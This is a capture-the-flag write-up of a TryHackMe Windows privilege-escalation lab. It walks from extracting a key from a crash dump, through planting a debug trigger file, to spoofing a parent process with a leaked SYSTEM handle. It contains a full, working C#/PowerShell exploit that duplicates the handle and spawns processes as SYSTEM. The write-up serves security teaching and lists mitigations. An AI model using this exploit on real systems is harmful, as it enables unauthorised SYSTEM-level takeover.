# TryHackMe AoC 2026 Side Quest 4 - crash dump → debug trigger → handle leak → SYSTEM. Live, Laugh, Love, and Privilege Escalate. ☕

<img width="1917" height="970" alt="Screenshot 2026-12-10 025150" src="https://github.com/user-attachments/assets/83ffea05-bebf-470e-a276-ad6e4435be42" />

**Difficulty:** Medium
**Category:** Windows Privilege Escalation
**Completed:** December 2026
**Concepts:** Crash dump analysis, Windows handle inheritance, parent-process spoofing, token theft

---

## Room Summary

A Windows 10 host runs a third-party monitoring service (`Timberline Systems Device Health`) running as `SYSTEM`. A careless developer left behind a crash dump and a debug mode that leaks a full-access process handle to a medium-privilege utility. By triggering debug mode and abusing handle inheritance, a standard user can spawn a `SYSTEM` shell via parent-process spoofing.

**Attack chain:**
```
Crash dump (memory artifact)
    └─> Licence key (Flag 1)
    └─> Debug-mode trigger file (TDHADEBUG.log)
        └─> SYSTEM service relaunches tray with /debug
            └─> Tray holds PROCESS_ALL_ACCESS handle to svchost.exe
                └─> DuplicateHandle + CreateProcess(PARENT_PROCESS)
                    └─> SYSTEM shell (Flag 2)
```

---

## 1. Initial Reconnaissance

Logged in via RDP as `testuser`. The service directory was visible at:

```
C:\ProgramData\Timberline Systems\Device Health\
├── crashdumps\svchost.exe.4392.dmp
├── config\              (permission-denied to testuser — ignore)
└── logs\
```

The crash dump was the obvious entry point. A 26 MB `.dmp` file from `svchost.exe` suggests the service recorded its own memory at crash time — likely containing sensitive runtime data.

**Key insight:** `ProgramData` folders often have inconsistent ACLs. Recursive enumeration returned "Access denied" on `config`, but non-recursive listings in subfolders worked fine.

---

## 2. Flag 1 — Extracting the Licence Key from the Crash Dump

The licence key was stored as a **UTF-16LE (wide) string** inside the dump. Standard `strings` or `findstr` searches miss it because each character is padded with a null byte.

### Attempt 1 (failed): `Select-String` with Unicode encoding

```powershell
Select-String -Path "C:\ProgramData\Timberline Systems\Device Health\crashdumps\*.dmp" `
              -Pattern "TDHA_LICENCE_KEY=[A-Za-z0-9_\-]+" `
              -Encoding Unicode -AllMatches
```

Returned nothing — `Select-String` reads line-by-line, but dump files have no line structure. The key may also be split by page boundaries.

### Attempt 2 (successful): Raw byte search in PowerShell

Rather than relying on a GUI tool (`strings64.exe` wasn't on `PATH`), I wrote a byte-level search:

```powershell
$path   = "C:\ProgramData\Timberline Systems\Device Health\crashdumps\svchost.exe.4392.dmp"
$bytes  = [System.IO.File]::ReadAllBytes($path)
$needle = [System.Text.Encoding]::Unicode.GetBytes("TDHA_LICENCE_KEY")

$idx = -1
for ($i = 0; $i -le $bytes.Length - $needle.Length; $i++) {
    $match = $true
    for ($j = 0; $j -lt $needle.Length; $j++) {
        if ($bytes[$i + $j] -ne $needle[$j]) { $match = $false; break }
    }
    if ($match) { $idx = $i; break }
}

if ($idx -ge 0) {
    $chunk = $bytes[$idx..($idx + 200)]
    $text  = [System.Text.Encoding]::Unicode.GetString($chunk)
    if ($text -match 'TDHA_LICENCE_KEY=([^\x00\s]+)') {
        Write-Host "FLAG: $($matches[1])"
    }
}
```

**Result:**
```
THM{************}
```

> **Lesson:** Crash dumps are essentially raw memory snapshots. When text tools fail, drop to bytes. UTF-16LE strings appear as `T\0D\0H\0A\0...` — grep won't see them, but a two-byte stride will.

---

## 3. Discovering the Debug-Mode Trigger

The service was installed at `C:\Program Files\Timberline Systems\Device Health\`. The tray executable (`TimberlineHealthTray.exe`) is a medium-privilege helper started by the SYSTEM service.

Reverse-engineering the service DLL (per the room's walkthrough) revealed a simple check:

```
if (FileExists("C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log"))
    LaunchTrayWithArgument("/debug");
```

The `logs\` folder had **weak ACLs**: `BUILTIN\Users` had `Write Data / Add File` permissions.

### Triggering debug mode

```powershell
New-Item "C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log" -Force
```

### First mistake: the tray was already running

The service only checks for the log file **on startup**, not continuously. Since `TimberlineHealthTray.exe` was already running (started at boot, **before** we created the log), the trigger had no effect.

**Fix — force a service relaunch:**

```powershell
Stop-Process -Id (Get-Process TimberlineHealthTray).Id -Force
Start-Sleep 25     # service respawns the tray within ~15–30s

$tray = (Get-Process TimberlineHealthTray).Id
(Get-CimInstance Win32_Process -Filter "ProcessId = $tray").CommandLine
```

**Expected output (proof of debug mode):**
```
"C:\Program Files\Timberline Systems\Device Health\TimberlineHealthTray.exe" /debug
```

### Verify SYSTEM parent

The tray's parent process is the SYSTEM service host:

```powershell
$parent = (Get-CimInstance Win32_Process -Filter "ProcessId = $tray").ParentProcessId
Get-CimInstance Win32_Process -Filter "ProcessId = $parent" | Select ProcessId, Name
```

```
ProcessId Name
--------- ----
     2360 svchost.exe
```

**Result:** Tray PID `5672` → parent SYSTEM `svchost.exe` PID `2360`. The debug-mode tray is now holding a `PROCESS_ALL_ACCESS` handle to its parent — that is the leak.

---

## 4. Confirming the Leaked Handle

Using Sysinternals `handle.exe` (found at `C:\Tools\Sysinternals\handle.exe`):

```powershell
$tray = (Get-Process TimberlineHealthTray).Id
& "C:\Tools\Sysinternals\handle.exe" -a -g -p $tray | Select-String "svchost"
```

Output:

```
270: Process  svchost.exe(2308)
     READ_CONTROL|DELETE|SYNCHRONIZE|WRITE_DAC|WRITE_OWNER|PROCESS_ALL_ACCESS
```

`PROCESS_ALL_ACCESS` on a `SYSTEM` process **from a medium-privilege process** is the vulnerability. Normally a `SYSTEM` service cannot hand this to a child — but handle inheritance in debug mode made it happen.

> **Note:** On subsequent sessions, the handle number and svchost PID changed (`270`/`2308` → `?`/`2360`). This is because the tray respawns and receives a fresh handle each time. **Never reuse handle numbers across sessions.**

---

## 5. Privilege Escalation — Parent-Process Spoofing

### The primitive

When `CreateProcess` creates a new process, the kernel copies the **security token** of the process whose handle is specified in `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`. If we can:

1. Duplicate the tray's handle to `svchost.exe` into our own process
2. Pass that duplicated handle as the parent attribute
3. Call `CreateProcess`

...then our new child inherits **SYSTEM's token** rather than ours.

### The exploit

The C# helper below handles all struct manipulation internally. PowerShell only passes the tray PID and svchost PID — no struct bugs, no `cb` field issues, no `New-Object Type+Sub` syntax traps.

```powershell
Add-Type -TypeDefinition @"
using System;using System.Runtime.InteropServices;
public class Z{
[DllImport("kernel32.dll")]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool DuplicateHandle(IntPtr a,IntPtr b,IntPtr c,out IntPtr d,uint e,bool f,uint g);
[DllImport("kernel32.dll")]public static extern IntPtr GetCurrentProcess();
[DllImport("kernel32.dll")]public static extern uint GetProcessId(IntPtr h);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("ntdll.dll")]public static extern int NtQuerySystemInformation(int c,IntPtr b,int l,out int r);
[DllImport("kernel32.dll",CharSet=CharSet.Unicode)]public static extern bool CreateProcess(string a,string b,IntPtr c,IntPtr d,bool e,uint f,IntPtr g,string h,ref SIEX i,out PI j);
[DllImport("kernel32.dll")]public static extern bool InitializeProcThreadAttributeList(IntPtr a,int b,uint c,ref IntPtr d);
[DllImport("kernel32.dll")]public static extern bool UpdateProcThreadAttribute(IntPtr a,uint b,IntPtr c,IntPtr d,IntPtr e,IntPtr f,IntPtr g);
[DllImport("kernel32.dll")]public static extern void DeleteProcThreadAttributeList(IntPtr a);

[StructLayout(LayoutKind.Sequential)]public struct SH{
  public IntPtr o,pid,hv; public uint ga; public ushort ct,ot; public uint ha,rv; }
[StructLayout(LayoutKind.Sequential,CharSet=CharSet.Unicode)]public struct SI{
  public int cb; public string r,d,t; public int x,y,xs,ys,xc,yc,fa,fl;
  public short sw,cb2; public IntPtr r2,si,so,se; }
[StructLayout(LayoutKind.Sequential)]public struct SIEX{public SI s;public IntPtr al;}
[StructLayout(LayoutKind.Sequential)]public struct PI{public IntPtr hp,ht;public int id,tid;}

public static string Go(int tp,int sp,string cmd){
  IntPtr ht=OpenProcess(0x40,false,tp);
  if(ht==IntPtr.Zero)return "E1:"+Marshal.GetLastWin32Error();

  // Enumerate all handles system-wide; find the tray's handle to svchost
  IntPtr hsv=IntPtr.Zero;int bl=1<<20,rl,st;IntPtr bf;
  while(true){
    bf=Marshal.AllocHGlobal(bl);
    st=NtQuerySystemInformation(64,bf,bl,out rl);
    if(st==0)break;
    Marshal.FreeHGlobal(bf);
    if(st!=unchecked((int)0xC0000004)){CloseHandle(ht);return "E2";}
    bl=rl>bl?rl:bl*2;
  }
  try{
    long n=Marshal.ReadIntPtr(bf).ToInt64();
    int sz=Marshal.SizeOf(typeof(SH));
    IntPtr es=(IntPtr)(bf.ToInt64()+IntPtr.Size*2);
    for(long i=0;i<n;i++){
      IntPtr p=(IntPtr)(es.ToInt64()+i*sz);
      SH e=(SH)Marshal.PtrToStructure(p,typeof(SH));
      if(e.pid.ToInt64()!=tp)continue;
      IntPtr dp;
      if(!DuplicateHandle(ht,e.hv,GetCurrentProcess(),out dp,0,false,2))continue;
      if(GetProcessId(dp)==(uint)sp){hsv=dp;break;}
      CloseHandle(dp);
    }
  }finally{Marshal.FreeHGlobal(bf);}

  if(hsv==IntPtr.Zero){CloseHandle(ht);return "E4-no-handle";}

  // Build PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = duplicated svchost handle
  IntPtr az=IntPtr.Zero;
  InitializeProcThreadAttributeList(IntPtr.Zero,1,0,ref az);
  SIEX s=new SIEX();
  s.s.cb=Marshal.SizeOf(typeof(SIEX));
  s.al=Marshal.AllocHGlobal(az);
  InitializeProcThreadAttributeList(s.al,1,0,ref az);

  IntPtr av=Marshal.AllocHGlobal(IntPtr.Size);
  Marshal.WriteIntPtr(av,hsv);
  UpdateProcThreadAttribute(s.al,0,(IntPtr)0x20000,av,
    (IntPtr)IntPtr.Size,IntPtr.Zero,IntPtr.Zero);

  PI pi;
  bool ok=CreateProcess(null,cmd,IntPtr.Zero,IntPtr.Zero,false,
    0x80010,IntPtr.Zero,"C:\\Windows\\System32",ref s,out pi);
  int er=Marshal.GetLastWin32Error();

  DeleteProcThreadAttributeList(s.al);
  Marshal.FreeHGlobal(av);
  Marshal.FreeHGlobal(s.al);
  CloseHandle(hsv);
  CloseHandle(ht);
  return ok?"OK:"+pi.id:"E5:"+er;
}
}
"@

# Get fresh PIDs and fire
$tp = (Get-Process TimberlineHealthTray).Id
$sp = (Get-CimInstance Win32_Process -Filter "ProcessId=$tp").ParentProcessId
"Tray=$tp Svchost=$sp"
[Z]::Go($tp,$sp,"cmd.exe /c whoami > C:\Users\testuser\proof.txt")
Start-Sleep 2
type C:\Users\testuser\proof.txt
```

**Result:**
```
Tray=5672 Svchost=2360
OK:3944
nt authority\system
```

`OK:3944` = child PID. `nt authority\system` = full SYSTEM privileges.

---

## 6. Flag 2 — Root Flag

### The ACL trap

My first attempt wrote the output to `C:\Windows\Temp\proof.txt`:

```powershell
[Z]::Go($tp, $sp, "cmd.exe /c whoami > C:\Windows\Temp\proof.txt")
```

The exploit succeeded (`OK:3944`), but `type C:\Windows\Temp\proof.txt` returned:

```
type : Access is denied
```

**Why:** Files created by `SYSTEM` in `C:\Windows\Temp` inherit an ACL that **excludes normal users** from reading. Even though `testuser` has Write access to `Temp`, the file's DACL denies Read.

**Fix:** write to **my own profile folder** `C:\Users\testuser\`, where files created by SYSTEM still inherit `testuser:Full Control`.

```powershell
[Z]::Go($tp,$sp,"cmd.exe /c whoami > C:\Users\testuser\proof.txt")
Start-Sleep 2
type C:\Users\testuser\proof.txt
```

```
nt authority\system
```

Exploit fully confirmed. Now grab the flag:

```powershell
[Z]::Go($tp,$sp,"cmd.exe /c dir C:\Users\Administrator\Desktop > C:\Users\testuser\ls.txt")
Start-Sleep 2
type C:\Users\testuser\ls.txt
```

Then read the flag:

```powershell
[Z]::Go($tp,$sp,"cmd.exe /c type C:\Users\Administrator\Desktop\flag.txt > C:\Users\testuser\flag.txt")
Start-Sleep 2
type C:\Users\testuser\flag.txt
```

**Result:**
```
THM{***********}
```

---

## 7. Lessons Learned

### 1. Never hardcode handle numbers or PIDs

Every tray relaunch assigns a new handle number. The final exploit uses a **dynamic handle finder** (`NtQuerySystemInformation(SystemExtendedHandleInformation)`) that scans the tray's handles, duplicates each candidate, and calls `GetProcessId` to verify. This works regardless of handle number, tray PID, or svchost PID.

### 2. Write SYSTEM-created files to your own profile

`SYSTEM` in a `PROCESS_ALL_ACCESS` shell still respects Windows ACLs. Files created in `C:\Windows\Temp`, `C:\ProgramData`, etc. will often be unreadable by `testuser`. **Always redirect output to `C:\Users\testuser\`** — that ACL is inherited from the profile.

### 3. The debug flag is a startup check, not a polling loop

Creating the log file after the tray already started does nothing. You must:

1. Create `TDHADEBUG.log`
2. **Kill** the running tray
3. Wait ~25 seconds for the service to respawn it
4. Verify `/debug` is in the new process's `CommandLine`

### 4. Use `ParentProcessId` instead of guessing svchost

Instead of hunting for the "correct" svchost among dozens via `tasklist /svc`, ask the OS directly:

```powershell
$parent = (Get-CimInstance Win32_Process -Filter "ProcessId=$tray").ParentProcessId
```

The tray's parent **is** the SYSTEM service host. Done.

### 5. PowerShell 5.1 struct bugs and how to dodge them

Two specific PowerShell pitfalls almost cost me the room:

- **`New-Object Type+SubType`** is parsed as addition, not nested type access. Use `[Type+SubType]::new()`.
- **Value-type struct field assignment doesn't persist.** `$si.StartupInfo.cb = ...` modifies a copy, not the original. This causes `CreateProcess` to return `Win32=87` (ERROR_INVALID_PARAMETER).

**Fix:** Do all struct manipulation **inside C#**. The `[Z]::Go(...)` helper avoids both issues because C# respects structs correctly.

### 6. THM web RDP clipboard ≠ local clipboard

The Guacamole web client uses a **side-panel clipboard**, not the browser's clipboard. To paste a long script:

1. Click the **left-edge arrow** on the browser tab
2. Open **Clipboard** panel
3. Paste into the panel's text box (this uses your local clipboard)
4. Click Done
5. Click into the remote terminal → `Ctrl+V`

Alternatively, use **mstsc.exe** with local clipboard sharing enabled.

---

## 8. Mitigations (Blue Team Perspective)

If this were a real finding:

1. **Revoke `Write Data` ACL** on `C:\ProgramData\Timberline Systems\Device Health\logs\` from `BUILTIN\Users`
2. **Remove crash dumps** or store them encrypted, with strict ACLs
3. **Do not pass process handles** to child processes — use named pipes or IPC instead
4. **Run the tray as `testuser`, not as a child of the SYSTEM service**, if it only needs UI access
5. **Audit** for `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` usage — very rare in legitimate software

---

## 9. References

- [Microsoft — Process Creation Flags](https://learn.microsoft.com/en-us/windows/win32/procthread/process-creation-flags)
- [Microsoft — `InitializeProcThreadAttributeList`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-initializeprocthreadattributelist)
- [Sysinternals — Handle](https://learn.microsoft.com/en-us/sysinternals/downloads/handle)
- [Guacamole — Clipboard sync](https://guacamole.apache.org/doc/gug/using-guacamole.html)
- Original walkthrough: [dev.to — TryHackMe AoC 2026 Side Quest 4](https://dev.to/appletech143/tryhackme-aoc-2026-side-quest-4-walkthrough-hand-me-down-46b8)

---

**Flags (my instance — yours will differ):**
- Flag 1: `THM{************}`
- Flag 2: `THM{**********}`

**Status:** ✅ Room completed
